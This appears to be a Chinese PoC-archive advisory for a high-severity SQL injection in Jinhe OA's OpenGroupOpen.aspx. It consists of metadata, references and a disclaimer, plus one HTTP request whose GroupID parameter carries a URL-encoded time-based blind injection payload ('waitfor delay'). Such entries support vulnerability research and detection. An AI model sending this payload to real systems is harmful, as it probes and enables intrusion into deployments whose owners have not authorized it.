---
title: 金和OA OpenGroupOpen.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2025-10-20'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1980110297586864128
biupoc_url: https://poc.biu.life/ti/EDm5lZ8dpI7hbPBY7WFroej835UwgDWTqSwLoDr00pVYdp68vT9s2SZvDZOlu1NrlFeS75aVZLDkZVUQeAMAmMeW
references:
- https://mrxn.net/jswz/jhsoft-OpenGroupOpen-sqli.html
- https://www.ddpoc.com/DVB-2025-10291.html
- https://vip.vulbox.com/detail/1980110297586864128
- https://cn-sec.com/archives/4602646.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/5
---

# 金和OA OpenGroupOpen.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EDm5lZ8dpI7hbPBY7WFroej835UwgDWTqSwLoDr00pVYdp68vT9s2SZvDZOlu1NrlFeS75aVZLDkZVUQeAMAmMeW) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2025-10-20
- **PoC 状态**：Public

## 描述

金和OA OpenGroupOpen.aspx SQL注入漏洞

## PoC

```http
GET /c6/Jhsoft.Web.AddMenu/OpenGroupOpen.aspx/?GroupID=%31%27%29%77%61%69%74%66%6f%72%20%64%65%6c%61%79%20%27%30%3a%30%3a%35%27%2d%2d&op=view HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
```

独立文件：[`pocs/2025/2025_金和oa-opengroupopen-aspx-sql注入漏洞.http`](../../pocs/2025/2025_金和oa-opengroupopen-aspx-sql注入漏洞.http)


## 参考链接

- https://mrxn.net/jswz/jhsoft-OpenGroupOpen-sqli.html
- https://www.ddpoc.com/DVB-2025-10291.html
- https://vip.vulbox.com/detail/1980110297586864128
- https://cn-sec.com/archives/4602646.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/5
